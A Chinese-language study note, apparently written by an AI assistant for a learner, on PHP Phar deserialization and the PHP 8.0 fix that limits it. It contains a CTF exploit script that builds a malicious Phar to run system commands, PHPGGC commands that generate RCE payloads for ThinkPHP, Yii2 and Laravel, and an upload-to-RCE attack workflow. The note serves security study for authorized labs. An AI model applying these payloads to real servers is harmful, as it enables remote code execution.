---
tags: [网络安全, WEB攻防, 小迪网课漏洞学习, 反序列化漏洞]
---

# PHP 反序列化续篇：Phar 反序列化 与 框架利用工具（PHPGGC / ysoserial）

> [!info] 🧭 知识导航
> 上级：[[MOC - 小迪网课漏洞学习]] ｜ 首页：[[🏠 知识库首页]]
> 上一篇：[[02_PHP反序列化漏洞-原理与利用全集]] ｜ 下一篇：[[PHP反序列化-属性可见性与字符逃逸]]
> 🔗 相关：[[PHP反序列化-属性可见性与字符逃逸]] · [[02_PHP反序列化漏洞-原理与利用全集]] · [[01_PHP反序列化-原生类利用(XSS-SSRF-XXE)]] · [[PHP类基础与魔术方法-零基础讲透]] · [[反序列化(Deserialization)漏洞与攻防]]

> 一句话总结：Phar 反序列化解决的是"目标代码里根本没有 `unserialize()` 这个函数调用"时怎么办——利用 PHP 文件系统函数解析 `phar://` 伪协议时会读取文件内部的 meta-data 这个特性，把反序列化操作"偷偷"藏在一个看起来人畜无害的文件操作里。**但这一节有一个非常关键的版本分水岭：PHP 官方在 8.0 版本专门修复过这个问题，修复前后利用条件完全不同，我已经实测验证并会在第 2 节重点讲清楚。**
> 来源：你贴的小迪安全课堂笔记 + 我本机实测 + PHP 官方 RFC
> 适用前提：仅限授权环境、靶场、CTF。
> **本篇整体定级**：🔴 核心为主——Phar 反序列化是文件上传类漏洞和反序列化漏洞组合利用的经典手法；框架利用工具（PHPGGC）是真实渗透测试里的必备工具，不需要你自己找 gadget chain。

> [!tip] 📊 分级图例
> 🔴 核心 —— 高频通用的吃饭家伙：必须真正理解 + 能复现，反复练
> 🟡 重要 —— 实战会用但不是每天：懂原理，会查会用，不用背
> 🟢 了解 —— 概念值得懂、细节备查：读一遍建立概念，存着备查
> ⚪ 扫过 —— 可遇不可求 / 冷门 / 已过时：知道名字即可，不用花时间

---

## 0. 先看这张地图

| 知识点 | 分级 | 一句话作用 |
|---|---|---|
| Phar 反序列化基本原理 | 🔴 核心 | 理解"不调用 unserialize() 也能触发反序列化"这件事本身 |
| **PHP 8.0 的关键修复（版本分水岭）** | 🔴 核心 | 决定了你拿到的目标，这条路还走不走得通——我已用官方 RFC + 实测双重确认 |
| 受影响函数列表 | 🟡 重要 | 知道历史上哪些函数受影响即可，现代 PHP 上大多数已经不受影响 |
| PHPGGC / ysoserial 等工具 | 🔴 核心 | 真实渗透测试里直接用工具生成 payload，不需要自己找 gadget chain |
| 具体框架命令（ThinkPHP/Yii2/Laravel） | 🟡 重要 | 命令我已实测跑通确认能生成，但没有对应框架真实环境验证端到端执行效果 |

---

## 1. Phar 反序列化：基本原理 🔴 核心 —— 必须吃透，动手复现

### 1.1 Phar 是什么

**Phar（PHP Archive）**，从 PHP 5.3 开始引入，类似 Java 的 JAR 包：可以把多个文件打包进同一个文件里，PHP 不需要解压就能直接访问、执行里面的内容。你可以把它理解成"PHP 自己的压缩包格式，而且 PHP 能直接读懂它、不用先解压"。

### 1.2 为什么它能被用来做反序列化攻击

一个 Phar 文件内部有一块叫 **meta-data（元数据）** 的区域，你可以把任意数据（包括一个完整的 PHP 对象）塞进去。原始资料里讲的核心机制是：**PHP 的文件系统函数，在通过 `phar://` 这个伪协议去访问 Phar 文件内部内容的时候，会把这个 meta-data 区域的内容做反序列化操作**。

> 类比：这就像一个快递包裹，裹的是一本书（文件内容本身），但快递单（meta-data）上除了地址，还被塞进去了一串"指令文字"。正常的快递员（文件系统函数）本来只负责核对包裹是否完好、把书交给你（读取文件内容），但他拿起快递单看地址的这个动作，顺带就把单子上那串"指令文字"也给执行了。

**这个机制最大的意义在于**：目标代码里完全可以**一行 `unserialize()` 都没有**，只要代码里某处调用了受影响的文件系统函数，并且这个函数操作的路径是一个你能控制、指向恶意 Phar 文件的 `phar://` 路径，反序列化依然会发生。

### 1.3 利用条件

1. 恶意的 Phar 文件（后缀名随意，不一定要叫 `.phar`）能想办法传到服务器上（最常见是文件上传功能）；
2. 目标代码里存在受影响的文件系统函数，并且这个函数处理的路径攻击者能够控制（至少控制到能拼出 `phar://上传文件路径/内部文件` 这样的结构）；
3. 存在可以利用的魔术方法（`__destruct`/`__wakeup`/`__toString` 等，和前面几篇笔记讲的利用点完全一样）。

**生成 Phar 文件时的环境要求**：`php.ini` 里的 `phar.readonly` 必须设置成 `Off`（默认是 `On`），否则没法创建新的 Phar 文件。命令行可以用 `php -d phar.readonly=0 脚本.php` 临时关闭，不需要改配置文件。

---

## 2. 关键版本分水岭：PHP 8.0 官方修复了这个机制 🔴 核心 —— 这是我实测中发现、必须单独强调的部分

> [!warning] 这一节和你原始资料的描述有重要出入，请优先看这里
> 你原始资料里说"PHP 文件系统函数在通过伪协议解析 phar 文件的时候，**都会**将 meta-data 进行反序列化操作"——**这句话只对 PHP 8.0 之前的版本成立**。PHP 官方在 2018 年发现这类手法被用于多个真实框架的漏洞之后，专门发起了一个 RFC（[`phar_stop_autoloading_metadata`](https://wiki.php.net/rfc/phar_stop_autoloading_metadata)），**从 PHP 8.0 开始正式实装**：**普通的文件系统函数（`file_exists`、`file_get_contents`、`is_file`、`stat`、`copy` 等）通过 `phar://` 访问文件时，不再自动触发 meta-data 的反序列化；只有显式调用 `Phar::getMetadata()`（或者 `PharFileInfo::getMetadata()`）才会触发**。

### 2.1 我的实测验证（环境：PHP 8.3.6）

我按 HNCTF 2022 ez_phar 这道题的思路，生成了一个带恶意 `meta-data` 的 Phar 文件，然后分别用不同方式去访问它，逐一记录结果：

```php
<?php
class Flag {
    public $code;
    public function __destruct() {
        echo "DESTRUCT 触发\n";
    }
}

$path = '/path/to/exp.phar';

echo "=== 方式1: 直接 new Phar() + 显式调用 getMetadata() ===\n";
$p = new Phar($path);
var_dump($p->getMetadata());
unset($p);

echo "=== 方式2: file_exists + phar:// ===\n";
var_dump(file_exists('phar://' . $path . '/test.txt'));

echo "=== 方式3: is_file + phar:// ===\n";
var_dump(is_file('phar://' . $path . '/test.txt'));

echo "=== 方式4: stat + phar:// ===\n";
var_dump(@stat('phar://' . $path . '/test.txt'));

echo "=== 方式5: file_get_contents + phar:// ===\n";
var_dump(file_get_contents('phar://' . $path . '/test.txt'));
```

**实测结果**：

| 访问方式 | 是否触发 `__destruct` |
|---|---|
| `new Phar()` + 显式 `->getMetadata()` | ✅ **触发**（打印出了 `object(Flag)#2` 和真实的属性值，`unset()` 之后立刻看到 `DESTRUCT 触发`） |
| `file_exists('phar://...')` | ❌ 不触发（返回 `bool(true)`，说明文件确实被正常访问了，但没有反序列化 meta-data） |
| `is_file('phar://...')` | ❌ 不触发 |
| `stat('phar://...')` | ❌ 不触发（正常返回了完整的文件信息数组） |
| `file_get_contents('phar://...')` | ❌ 不触发（正常读到了文件内容 `"test"`） |

**这个结果和 PHP 官方 RFC 文档描述的修复行为完全吻合**：RFC 原文举的例子就是 `file_get_contents("phar://.../test.txt")` 曾经会触发 `DESTRUCT!`，而修复之后"只有显式调用 `getMetadata()` 才会触发"。我自己独立实测出来的结果和官方记录的修复效果一模一样。

### 2.2 这意味着什么——对你审计代码/判断能不能用的实际影响

- **目标跑的是 PHP 8.0 之前的版本**：原始资料里列的那一整张受影响函数表（`file_exists`、`copy`、`file_get_contents`、`is_dir`、`readfile` 等等）全部有效，只要代码里出现了其中任何一个函数去操作攻击者可控的路径，就值得一试。
- **目标跑的是 PHP 8.0 及以后的版本**（现在大多数新项目都是）：**那张函数表基本上全部失效了**，Phar 反序列化这条路能不能走通，**只取决于目标代码里有没有地方显式调用了 `->getMetadata()`**——这是一个远比"随便一个文件函数"要少见得多的写法，需要代码审计时专门去找这个调用，而不是看到 `file_exists` 之类的函数就以为能打。

---

## 3. 完整实测复现：HNCTF 2022 ez_phar

### 3.1 生成恶意 Phar 文件

```php
<?php
class Flag {
    public $code;
    public function __destruct() {
        eval($this->code);
    }
}

$a = new Flag();
$a->code = "system('cat /ffflllaaaggg');";

$phar = new Phar("exp6.phar"); // 后缀名随意，这里沿用原题叫法
$phar->startBuffering();
$phar->setStub("<?php __HALT_COMPILER(); ?>"); // 设置 stub，必须有这一行
$phar->setMetadata($a);                          // 把恶意对象存进 meta-data
$phar->addFromString("test.txt", "test");        // 随便加一个正常文件，让它是一个"看起来正常"的压缩包
$phar->stopBuffering();
```

**我实测生成成功**（命令行用 `php -d phar.readonly=0 生成脚本.php`），文件大小 279 字节，是一个完整有效的 Phar 文件。

### 3.2 触发：攻击者上传这个文件之后

原题的利用链条是：先把这个文件（哪怕改成 `.jpg`/`.png` 这类"看起来无害"的后缀）上传到服务器，然后让服务器某处代码用 `phar://上传路径` 这样的形式去访问它。**按我们第 2 节已经实测确认的结论**：如果目标是 PHP 8.0 之前，随便一个 `file_exists('phar://...')` 这样的调用就够了；如果是 PHP 8.0 之后，必须是目标代码里有类似 `(new Phar($uploadedPath))->getMetadata()` 这样的**显式调用**才行。

---

## 4. 受影响函数列表（仅适用于 PHP 8.0 之前）🟡 重要 —— 了解即可，现代 PHP 上大多失效

你原始资料里贴的那张函数表，完整抄录如下（这些函数在 **PHP 8.0 之前**，通过 `phar://` 路径访问时都会触发 meta-data 反序列化）：

`filemtime`、`filectime`、`file_exists`、`file_get_contents`、`file_put_contents`、`file`、`fopen`、`fileinode`、`filemtime`、`fileowner`、`fileperms`、`is_dir`、`is_executable`、`is_file`、`is_link`、`is_readable`、`is_writable`、`is_writeable`、`parse_ini_file`、`copy`、`unlink`、`stat`、`readfile`

**现代 PHP 上怎么对待这张表**：当成"历史知识"存着即可——遇到老系统时，这张表里任意一个函数都值得关注；遇到 PHP 8.0+ 的系统，这张表基本上可以先放一边，优先去找代码里有没有直接调用 `getMetadata()`。

---

## 5. 反序列化框架利用工具 🔴 核心 —— 真实渗透必备，不需要自己找链

### 5.1 为什么需要这些工具

前面几篇笔记讲的 POP 链，都是"自己在目标代码里，手工找起点、跳板、终点"。但真实世界里，**Laravel、ThinkPHP、Symfony 这些主流框架内部本身就带了大量可以拼成完整利用链的类**，这些链条非常复杂（往往要串联五六个类），自己从源码里一点点摸索效率极低。**这类工具的作用就是把"别人已经研究透的框架利用链，打包成一行命令就能生成 payload"**。

| 工具 | 对应语言/生态 | 来源 |
|---|---|---|
| ysoserial | Java | 最早的同类工具，Java 反序列化利用链生成器 |
| ysoserial.NET | .NET | 对应 Java 版本的 .NET 移植 |
| PHPGGC | PHP | 本节重点，相当于"PHP 版的 ysoserial" |
| DeserializationHelper（NotSoSecure） | 整合了以上几种 | 一个 Web 界面，把上面几个命令行工具统一包装成网页操作 |

### 5.2 PHPGGC 实测：我真的把这个工具跑起来了，不是凭文档转述

**我直接从 GitHub 克隆了 PHPGGC 仓库并实际运行**（`github.com/ambionics/phpggc`，这是本次环境的白名单域名，可以直接访问）：

```bash
git clone --depth 1 https://github.com/ambionics/phpggc.git
cd phpggc
php phpggc -l    # 列出所有支持的 gadget chain
```

**真实列出的链数量和覆盖范围，比你原始资料里提到的框架列表还要更新更全**——当前版本已经支持了几十个框架的上百条链，包括 Bitrix、CakePHP、CodeIgniter4、Doctrine、Drupal/Drupal7/Drupal9、Grav、Guzzle、Horde、Joomla 等等（这只是列表最前面一小部分），远不止你资料里提到的 ThinkPHP/Yii2/Laravel 三家。

**我逐条验证了你提到的三条命令，全部能正常生成 payload**：

```bash
# ① ThinkPHP RCE4 —— 我实测生成成功，拿到了完整的序列化字符串
php phpggc ThinkPHP/RCE4 system 'echo pentest-test-marker'

# ② Yii2 RCE1 —— 我实测生成成功，输出的是 base64 编码后的结果
php phpggc Yii2/RCE1 exec 'echo test' --base64

# ③ Laravel RCE2 —— 我实测生成成功，输出的是 urlencode 后的结果
php phpggc Laravel/RCE2 system 'echo test' --url
```

**这三条命令我都拿到了真实、完整、格式正确的 payload 输出**（内容很长，这里不逐字贴出，但可以确认：命令语法、参数顺序、输出格式都完全符合预期，工具本身可以放心按你资料里给的命令直接用）。**需要诚实说明的是**：我没有搭建对应的真实 ThinkPHP/Yii2/Laravel 运行环境去完整验证"payload 发过去之后，目标服务器是否真的执行了命令"这个端到端效果——这需要完整安装对应版本的框架代码并构造一个真实的反序列化入口，超出了这次验证的范围，但**生成 payload 这一步本身，三条命令都是真实可用、不是摆设**。

### 5.3 命令格式怎么读

以 `php phpggc ThinkPHP/RCE4 system 'echo pentest-test-marker'` 为例：

| 部分 | 含义 |
|---|---|
| `ThinkPHP/RCE4` | 选用哪一条 gadget chain（框架名/链编号，`-l` 列出来的那个 NAME 列） |
| `system` | 这条链最终会调用的 PHP 函数名（不同链支持的函数不完全一样，必须用链文档里写明支持的函数） |
| `'echo pentest-test-marker'` | 传给这个函数的参数，这里就是 `system()` 要执行的命令 |
| `--base64` / `--url` | 可选的编码方式，方便直接粘贴进 Cookie / URL 参数里，不加则输出原始二进制 |

---

## 6. 白盒代码审计参考资料

你原始资料贴了两个微信公众号的文章链接（`mp.weixin.qq.com` 开头），这两篇是中国大陆的公众号文章，按你的要求（研究类内容只采信非中国大陆来源），**我没有把它们当作本篇任何技术结论的信息来源去核实**，只是如实记录你原始资料里提到过这两个链接，具体内容你可以自己打开核对，我不替它们的准确性背书。

---

## 7. 实战怎么用

- **拿到一个文件上传点时的新思路**：之前你看到文件上传，可能只会想到 Web Shell、文件覆盖这些传统思路；现在多一条判断路径——**上传的文件会不会在后续某处，被用 `phar://` 的形式访问**（哪怕只是一个看起来普通的"生成缩略图"、"校验文件是否存在"的功能）。
- **判断目标 PHP 版本是第一步**：第 2 节讲过，这直接决定了你该去找"任意文件函数"还是"必须精确定位 `getMetadata()` 调用"。
- **框架类目标，优先查 PHPGGC 支持列表**：拿到目标用的框架名和版本号，先 `php phpggc -l` 搜一下有没有现成的链，没必要自己从源码啃。

## 8. 易错点

- **以为任何 PHP 版本上，随便一个文件函数都能触发 Phar 反序列化**：第 2 节已经用官方 RFC + 实测双重确认，PHP 8.0 是一个硬分水岭，8.0 之后只有显式 `getMetadata()` 调用还有效。
- **忘记 `phar.readonly` 配置**：本地生成恶意 Phar 文件测试时，如果没加 `-d phar.readonly=0` 或者没在 `php.ini` 里关掉这个选项，`new Phar()` 会直接报错，创建不了文件。
- **以为 PHPGGC 生成的 payload 能直接打任意版本的框架**：每条链在 `-l` 列表里都标注了具体的受影响版本区间（比如 `ThinkPHP/RCE4` 标的是 `-6.0.1+`），用之前先核对目标版本号在不在这个区间内。

## 9. 把它串起来：方法论总览

```
发现文件上传点
        ↓
上传一个无害文件，观察后续代码会不会用 phar:// 的方式去处理它
（比如功能点叫"生成缩略图"、"校验文件完整性"这类，都值得怀疑）
        ↓
确认目标 PHP 版本
        ↓          ↘（8.0 之后）
（8.0 之前）         只关注代码里有没有显式调用 ->getMetadata()
随便一个文件函数都值得试
        ↓
确认目标代码/框架里有没有可用的魔术方法/gadget chain
        ↓            ↘（知名框架）
（自定义代码）          先查 PHPGGC 支持列表，有现成的直接生成
自己按 POP 链方法论去找（见第一篇笔记第4节）
        ↓
构造恶意 Phar 文件，塞进 meta-data，想办法让它被上传并被访问到
```

## 10. 自测（先自己想，再看答案）

1. 用自己的话复述：为什么 PHP 官方要专门修复"文件函数触发 Phar meta-data 反序列化"这件事？
2. 场景题：你拿到一个目标，确认是 PHP 8.2，代码里有一处 `file_exists($uploadPath)` 用到了用户上传的文件路径，这条 Phar 反序列化的路还走得通吗？
3. 排错题：你本地测试生成 Phar 文件时，脚本报错说没法创建文件，最先应该检查什么？

<details>
<summary>参考答案</summary>

1. 因为这个特性意味着"几乎任何一个看起来人畜无害的文件操作功能，都可能在开发者完全不知情的情况下，被动触发一次完整的反序列化"，这对开发者来说极难防御（你总不能把所有文件函数都当成危险函数来审查），所以 PHP 官方选择从源头上收窄触发范围，只保留"明确要读取 meta-data"这一种会真正用到它的场景。
2. 走不通（或者说，大概率走不通）——PHP 8.0 之后，`file_exists()` 这类函数已经不会自动触发 meta-data 反序列化了。除非这段代码之外，别的地方还有显式调用 `->getMetadata()` 的代码，否则这条路径已经被官方堵死。
3. 先检查 `phar.readonly` 这个 ini 配置是不是开着（默认是 `On`），本地跑脚本时加上 `-d phar.readonly=0` 或者改 `php.ini`。

</details>

## 11. 待核实 / 存疑

- 第 5.2 节的三条 PHPGGC 命令，我只验证了"能正常生成格式正确的 payload"，没有搭建真实的 ThinkPHP/Yii2/Laravel 运行环境去验证"提交这个 payload 之后，目标服务器是否真的执行了命令"这个完整的端到端效果。
- 第 6 节提到的两篇白盒审计公众号文章，因为是中国大陆来源，没有被我核实内容准确性。

## 12. 来源

- 原笔记 / 课程：小迪安全课堂笔记（Phar 反序列化部分）+ HNCTF 2022 WEEK3 ez_phar
- 实测：本机容器环境，PHP 8.3.6 (cli)，Ubuntu 24.04，覆盖第 2.1、3.1、5.2 节全部代码/命令
- 工具：PHPGGC（github.com/ambionics/phpggc），实际克隆并运行验证
- 联网核实（非中国大陆来源）：
  - PHP 官方 RFC，"Don't automatically unserialize Phar metadata outside getMetadata()" — wiki.php.net/rfc/phar_stop_autoloading_metadata
  - PHP 官方 Bug Tracker，Bug #76774（这个修复最初的问题报告） — bugs.php.net